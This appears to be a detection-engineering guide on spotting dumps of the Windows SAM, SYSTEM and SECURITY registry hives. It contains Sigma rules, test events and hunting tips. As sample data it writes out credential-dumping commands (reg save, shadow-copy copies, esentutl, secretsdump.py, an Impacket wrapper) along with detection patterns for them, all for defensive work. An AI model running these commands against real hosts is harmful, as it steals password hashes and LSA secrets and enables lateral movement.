# Registry hive dumps

> Catch SAM, SYSTEM and SECURITY hives saved with reg.exe or copied out of a shadow copy.

Source: https://detection.studio/docs/deeper/hive-dumps

> [!TIP] Page summary
> - Alert on `reg save` or `reg export` of `HKLM\SAM`, `HKLM\SYSTEM` or `HKLM\SECURITY`, with either the short or the long root name, and match `reg.exe` by `OriginalFileName` too.
> - In the same rule, alert on any command line that names a `HarddiskVolumeShadowCopy` device and a file under `\config\`.
> - Exclude your backup agent by its full parent path in a [filter file](https://detection.studio/docs/filtering).

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy). 4688 has no `OriginalFileName`. |
| [Windows file creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-11-filecreate) | Sysmon event 11: a process creates a file or overwrites an existing one, in a path the configuration includes | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 11, or an EDR sensor |
| [Security 5145](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5145) | A client asks for access to a file, folder or named pipe over a share and Windows checks the request | [Audit](https://detection.studio/docs/sources/windows#audit-policy) "Detailed File Share" for success |

## Three hives, two routes

If you rely on alerts for LSASS access, you can miss credential theft from copies of three registry hives. Most endpoint products watch LSASS closely, but extracting credentials from these copies leaves it untouched.

The SAM hive holds the local account hashes, SECURITY holds LSA secrets and cached domain logons, and SYSTEM holds the boot key that decrypts both. The attacker runs Impacket's `secretsdump.py` on their own machine.

```bash
secretsdump.py -sam sam.save -system system.save -security security.save LOCAL
```

| Route | Command line |
| --- | --- |
| `reg save` | `reg save HKLM\SAM C:\Windows\Temp\sam.save` |
| Long root name | `reg.exe save HKEY_LOCAL_MACHINE\SECURITY sec.hiv` |
| Shadow copy | `copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy3\Windows\System32\config\SAM C:\Users\Public\s` |

On the affected host, look for how the copies were made. Windows locks the hive files while it's running. A plain `copy C:\Windows\System32\config\SAM` fails, so the operator either asks the registry to write a copy or reads the file from a snapshot. The snapshot route is the same one used against `ntds.dit`, covered on the [NTDS.dit extraction](https://detection.studio/docs/deeper/ntds) page.

## Common rule failures

A first version of this rule often copies one command from a report and keys on the SAM hive, the one most people have heard of.

```sigma live exercise focus="6-9"
title: SAM hive saved with reg.exe
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\reg.exe'
    CommandLine|contains: 'save hklm\sam'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker saves the SAM hive to the Windows temp folder", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SAM C:\\Windows\\Temp\\sam.save"},
  {"_expect": true, "_note": "The same attacker saves the SYSTEM hive for the boot key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SYSTEM C:\\Windows\\Temp\\system.save"},
  {"_expect": true, "_note": "An attacker uses the long root name and quotes for the SECURITY hive", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg.exe save \"HKEY_LOCAL_MACHINE\\SECURITY\" C:\\Users\\Public\\sec.hiv /y"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of reg.exe from ProgramData", "Image": "C:\\ProgramData\\svc.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "svc.exe save HKLM\\SAM C:\\ProgramData\\s.dat"},
  {"_expect": true, "_note": "An attacker copies the SAM file out of a shadow copy", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy3\\Windows\\System32\\config\\SAM C:\\Users\\Public\\s"},
  {"_expect": false, "_note": "An admin reads a service's start type", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\Spooler /v Start"},
  {"_expect": false, "_note": "A packaging script saves an application's settings key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SOFTWARE\\Contoso\\Viewer C:\\Build\\viewer.hiv"}
]
```

One of five dumps alerts. Before reading on, try to catch the SYSTEM and SECURITY saves, the long root name, the renamed binary and the shadow copy, while the query and the application key stay quiet.

## How to fix it

> [!SUCCESS]- Show the answer
> Split the binary, the verb and the hive into separate selections, so the order of words and the root's spelling stop mattering. The fix follows SigmaHQ's [Dumping of Sensitive Hives Via Reg.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_reg_dumping_sensitive_hives.yml) and [Sensitive File Access Via Volume Shadow Copy Backup](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_sensitive_file_access_shadowcopy.yml). Matching `OriginalFileName` catches the renamed copy, because Windows reads that name from the file's version resource and renaming the file does not change it.
>
> The hive values end without a trailing backslash on purpose, so `HKLM\SAM` matches whether it is followed by a space, a quote or the end of the line. In exchange, saving a subkey such as `HKLM\SYSTEM\CurrentControlSet` also alerts, which SigmaHQ avoids with a regular expression. The extra alert is acceptable. Saving a SYSTEM subkey to disk is rare in a normal week.

```sigma live focus="7-34"
title: Sensitive registry hive dumped
id: 0c7a5e21-9d4b-4f3e-8a61-2b5f7c9d1e84
logsource:
  product: windows
  category: process_creation
detection:
  selection_reg_img:
    - Image|endswith: '\reg.exe'
    - OriginalFileName: 'reg.exe'
  selection_reg_verb:
    CommandLine|contains:
      - ' save '
      - ' export '
  selection_reg_hive:
    CommandLine|contains:
      - 'hklm\sam'
      - 'hklm\system'
      - 'hklm\security'
      - 'hkey_local_machine\sam'
      - 'hkey_local_machine\system'
      - 'hkey_local_machine\security'
  selection_vss_device:
    CommandLine|contains: 'GLOBALROOT\Device\HarddiskVolumeShadowCopy'
  selection_vss_file:
    CommandLine|contains:
      - '\config\SAM'
      - '\config\SYSTEM'
      - '\config\SECURITY'
  selection_esent_img:
    - Image|endswith: '\esentutl.exe'
    - OriginalFileName: 'esentutl.exe'
  selection_esent_cli:
    CommandLine|contains|all:
      - '/vss'
      - '\config\'
  condition: all of selection_reg_* or all of selection_vss_* or all of selection_esent_*
level: high
```
```json events
[
  {"_expect": true, "_note": "An attacker saves the SAM hive to the Windows temp folder", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SAM C:\\Windows\\Temp\\sam.save"},
  {"_expect": true, "_note": "The same attacker saves the SYSTEM hive for the boot key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SYSTEM C:\\Windows\\Temp\\system.save"},
  {"_expect": true, "_note": "An attacker uses the long root name and quotes for the SECURITY hive", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg.exe save \"HKEY_LOCAL_MACHINE\\SECURITY\" C:\\Users\\Public\\sec.hiv /y"},
  {"_expect": true, "_note": "An attacker runs a renamed copy of reg.exe from ProgramData", "Image": "C:\\ProgramData\\svc.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "svc.exe save HKLM\\SAM C:\\ProgramData\\s.dat"},
  {"_expect": true, "_note": "An attacker copies the SAM file out of a shadow copy", "Image": "C:\\Windows\\System32\\cmd.exe", "OriginalFileName": "Cmd.Exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy3\\Windows\\System32\\config\\SAM C:\\Users\\Public\\s"},
  {"_expect": true, "_note": "An attacker copies the locked SAM file through a snapshot with esentutl", "Image": "C:\\Windows\\System32\\esentutl.exe", "OriginalFileName": "esentutl.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "esentutl.exe /y /vss C:\\Windows\\System32\\config\\SAM /d C:\\Users\\Public\\s.dat"},
  {"_expect": false, "_note": "An admin reads a service's start type", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\Spooler /v Start"},
  {"_expect": false, "_note": "A packaging script saves an application's settings key", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "reg save HKLM\\SOFTWARE\\Contoso\\Viewer C:\\Build\\viewer.hiv"},
  {"_expect": false, "_note": "The Contoso backup agent saves the SYSTEM hive for bare-metal restore", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Program Files\\Contoso\\Backup\\cbagent.exe", "CommandLine": "reg.exe save HKLM\\SYSTEM D:\\BMR\\system.hiv /y"},
  {"_expect": true, "_note": "An attacker uses the backup agent's remote command feature to save SAM to a share", "Image": "C:\\Windows\\System32\\reg.exe", "OriginalFileName": "reg.exe", "ParentImage": "C:\\Program Files\\Contoso\\Backup\\cbagent.exe", "CommandLine": "reg.exe save HKLM\\SAM \\\\192.0.2.50\\drop\\sam.hiv /y"}
]
```
```yaml filter focus="8-10"
title: Contoso backup agent saves hives
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0c7a5e21-9d4b-4f3e-8a61-2b5f7c9d1e84 # Sensitive registry hive dumped
  selection:
    ParentImage: 'C:\Program Files\Contoso\Backup\cbagent.exe'
    CommandLine|endswith: ' D:\BMR\system.hiv /y'
  condition: not selection
```

The filter pins both the parent and the destination the agent writes to, because a parent path alone would hide the last event. In that event an attacker drives the backup agent's remote command feature to save SAM to their own share. You should plan for backup products with a "run a command on this host" feature, as they're common.

## Routes the rule misses

Lookalike verbs such as `ˢave` and `eˣport` get past a rule that looks for `save`. They use Unicode modifier letters, and Windows maps some of those characters to plain ASCII before `reg.exe` parses its arguments, so the command still runs. SigmaHQ's version lists them, so add its lookalike verbs if you take the hive selections from this page.

Impacket's `secretsdump.py` run against a remote host does not start `reg.exe` there. It starts the Remote Registry service if it is stopped and asks it to save each hive to `..\Temp\` with a name of eight random letters and a `.tmp` extension, then reads the files back over the `ADMIN$` share. The Remote Registry service runs inside `svchost.exe`, so Sysmon event 11 records a file such as `C:\Windows\Temp\hYqXeLwB.tmp` created by `svchost.exe`. That shape is specific enough to alert on.

```sigma live focus="6-9"
title: Registry hive saved to Windows Temp over Remote Registry
logsource:
  product: windows
  category: file_event
detection:
  selection:
    Image|endswith: '\svchost.exe'
    TargetFilename|re: '^C:\\Windows\\Temp\\[A-Za-z]{8}\.tmp$'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "secretsdump makes Remote Registry save the SAM hive", "EventID": 11, "Image": "C:\\Windows\\system32\\svchost.exe", "TargetFilename": "C:\\Windows\\Temp\\hYqXeLwB.tmp"},
  {"_expect": false, "_note": "Defender's signature updater writes a temp file with a longer name", "EventID": 11, "Image": "C:\\Windows\\system32\\svchost.exe", "TargetFilename": "C:\\Windows\\Temp\\MpSigStub-0412.tmp"},
  {"_expect": false, "_note": "An installer writes an eight-letter temp file", "EventID": 11, "Image": "C:\\Windows\\Temp\\setup.exe", "TargetFilename": "C:\\Windows\\Temp\\AbCdEfGh.tmp"}
]
```

The file event carries no service name, so other services hosted in `svchost.exe` that happen to write eight-letter `.tmp` names will match too. It's best to run it for a week before paging on it, and pair it with the Remote Registry service start in the System log, which turns an odd file into a clear sign of a remote dump.

On the target host, the same dump shows up in Security event 5145 when secretsdump reads each file back through `ADMIN$`. SigmaHQ's [Possible Impacket SecretDump Remote Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_impacket_secretdump.yml) looks for `SYSTEM32\` and `.tmp` in `RelativeTargetName`, but current Impacket saves to `..\Temp\` and reads `Temp\<eight letters>.tmp`. That rule misses it. The rule below matches the current path instead.

```sigma live focus="6-10"
title: Hive read back over ADMIN$ by secretsdump
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 5145
    ShareName|endswith: '\ADMIN$'
    RelativeTargetName|re: '^Temp\\[A-Za-z]{8}\.tmp$'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "secretsdump reads the saved SAM hive back through ADMIN$", "EventID": 5145, "ShareName": "\\\\*\\ADMIN$", "RelativeTargetName": "Temp\\hYqXeLwB.tmp", "IpAddress": "192.0.2.50"},
  {"_expect": false, "_note": "An older secretsdump path that the SigmaHQ rule targets", "EventID": 5145, "ShareName": "\\\\*\\ADMIN$", "RelativeTargetName": "SYSTEM32\\hYqXeLwB.tmp", "IpAddress": "192.0.2.50"},
  {"_expect": false, "_note": "A deployment tool copies an installer through ADMIN$", "EventID": 5145, "ShareName": "\\\\*\\ADMIN$", "RelativeTargetName": "Temp\\ContosoAgentSetup.msi", "IpAddress": "198.51.100.20"}
]
```

Keep the SigmaHQ rule beside this one. An older Impacket build on the attacker's laptop still writes the old path. Event 5145 comes from the Detailed File Share audit subcategory, which is noisy on file servers. Start with workstations and member servers.

## Severity

The process rule pages at high on workstations and servers alike. A hive save outside a known backup job has no ordinary explanation. The filter keeps the one exception narrow. The Remote Registry file rule starts at medium until a week of data shows which services, if any, share its file name shape. Unless the process rule fired on a SYSTEM subkey alone, treat its hit as a confirmed credential dump. A hit on the file rule becomes one once the file turns out to be a hive. Reset the local administrator password on the host, and on every host that shares it if LAPS isn't deployed, because the SAM hash is all [pass-the-hash](https://detection.studio/docs/deeper/pass-the-hash) needs. In the SonicWall Email Security intrusion, Mandiant found one local Administrator password shared across many hosts, which gave the attacker lateral movement straight after the `reg save`.

## Hunting tips

Search your fleet for the suffix Impacket's `wmiexec.py` adds to a hive save, and you'll find every command the operator sent in the same session. The tool wraps every command the same way:

```batch
cmd.exe /Q /c <command> 1> \\127.0.0.1\ADMIN$\__<time> 2>&1
```

Mandiant's UNC3313 write-up shows three `reg save` lines with the same `__1637143994.2306612` suffix. The number is the Unix time `wmiexec.py` started, set once per run.

## Prevention and testing

Limit what a stolen hive holds. Any administrator can save one. Windows LAPS sets a different local administrator password on each host, so a stolen SAM hash opens one machine. A lower `CachedLogonsCount` on servers leaves fewer domain logons in the SECURITY hive.

The [Atomic Red Team test](https://detection.studio/docs/detection-as-code/deployment#run-one-atomic-by-hand) saves all three hives to `%TEMP%` with `reg save`, so expect three alerts.

```powershell
$guid = '5c2571d0-1572-416d-9676-812e64ca9f44'
Invoke-AtomicTest T1003.002 -TestGuids $guid
Invoke-AtomicTest T1003.002 -TestGuids $guid -Cleanup
```

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Registry dump of SAM, creds, and secrets](https://detection.studio/labs/replay?test=T1003.002-1) | 1, up to high |
| [Dumping of SAM, creds, and secrets(Reg Export)](https://detection.studio/labs/replay?test=T1003.002-8) | 1, up to high |
| [esentutl.exe SAM copy](https://detection.studio/labs/replay?test=T1003.002-3), 0:12 video | 4, up to high |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Potential SAM Database Dump](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/file/file_event/file_event_win_sam_dump.yml) | SigmaHQ/sigma | File events for the output names that dump tools and HiveNightmare write, such as `\sam.save` and `\hive_sam_` |
| [Transferring Files with Credential Data via Network Shares](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_transf_files_with_cred_data_via_network_shares.yml) | SigmaHQ/sigma | Event 5145 reads of `config\SAM`, `SECURITY`, `SYSTEM` or `ntds.dit` over a share |
| [Possible Impacket SecretDump Remote Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/security/win_security_impacket_secretdump.yml) | SigmaHQ/sigma | Event 5145 for the older `SYSTEM32\*.tmp` path, see the note above |
| [PowerShell SAM Copy](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_sam_access.yml) | SigmaHQ/sigma | `Copy-Item` and .NET copies of `config\sam` from a shadow copy |
| [VolumeShadowCopy Symlink Creation Via Mklink](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_cmd_mklink_shadow_copies_access_symlink.yml) | SigmaHQ/sigma | Stable, `mklink` to a shadow copy device, the step before reading locked hives through it |
| [Critical Hive In Suspicious Location Access Bits Cleared](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/builtin/system/microsoft_windows_kernel_general/win_system_susp_critical_hive_location_access_bits_cleared.yml) | SigmaHQ/sigma | Kernel-General event 16 when a `SAM` or `SECURITY` hive under `\Temp\` is accessed |
| [Possible Impacket SecretDump Remote Activity - Zeek](https://github.com/SigmaHQ/sigma/blob/master/rules/network/zeek/zeek_smb_converted_win_impacket_secretdump.yml) | SigmaHQ/sigma | The same `ADMIN$` read seen from Zeek's SMB logs, with the same older path |
| [SecretsDump File Modification](https://github.com/mbabinski/Sigma-Rules/blob/main/2024_RedCanary_ThreatDetectionReport/technique_os_cred_dumping_secretsdump_file_modification.yml) | mbabinski/Sigma-Rules | Experimental, `svchost.exe` loading `regsvc.dll`, which doesn't depend on the dump path |

## References

- [SigmaHQ: Dumping of Sensitive Hives Via Reg.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_reg_dumping_sensitive_hives.yml)
- [SigmaHQ: Sensitive File Access Via Volume Shadow Copy Backup](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_sensitive_file_access_shadowcopy.yml)
- [SigmaHQ: Copying Sensitive Files with Credential Data](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_esentutl_sensitive_file_copy.yml)
- [Impacket: secretsdump.py](https://github.com/fortra/impacket/blob/master/examples/secretsdump.py)
- [Mandiant: Left On Read, Telegram malware spotted in latest Iranian cyber espionage activity](https://cloud.google.com/blog/topics/threat-intelligence/telegram-malware-iranian-espionage)
- [Mandiant: Zero-day exploits in SonicWall Email Security lead to enterprise compromise](https://cloud.google.com/blog/topics/threat-intelligence/zero-day-exploits-in-sonicwall-email-security-lead-to-compromise)
- [Kevin Beaumont: HiveNightmare proof of concept](https://github.com/GossiTheDog/HiveNightmare)
- [Impacket: wmiexec.py](https://github.com/fortra/impacket/blob/master/examples/wmiexec.py)
- [ATT&CK T1003.002: Security Account Manager](https://attack.mitre.org/techniques/T1003/002/)
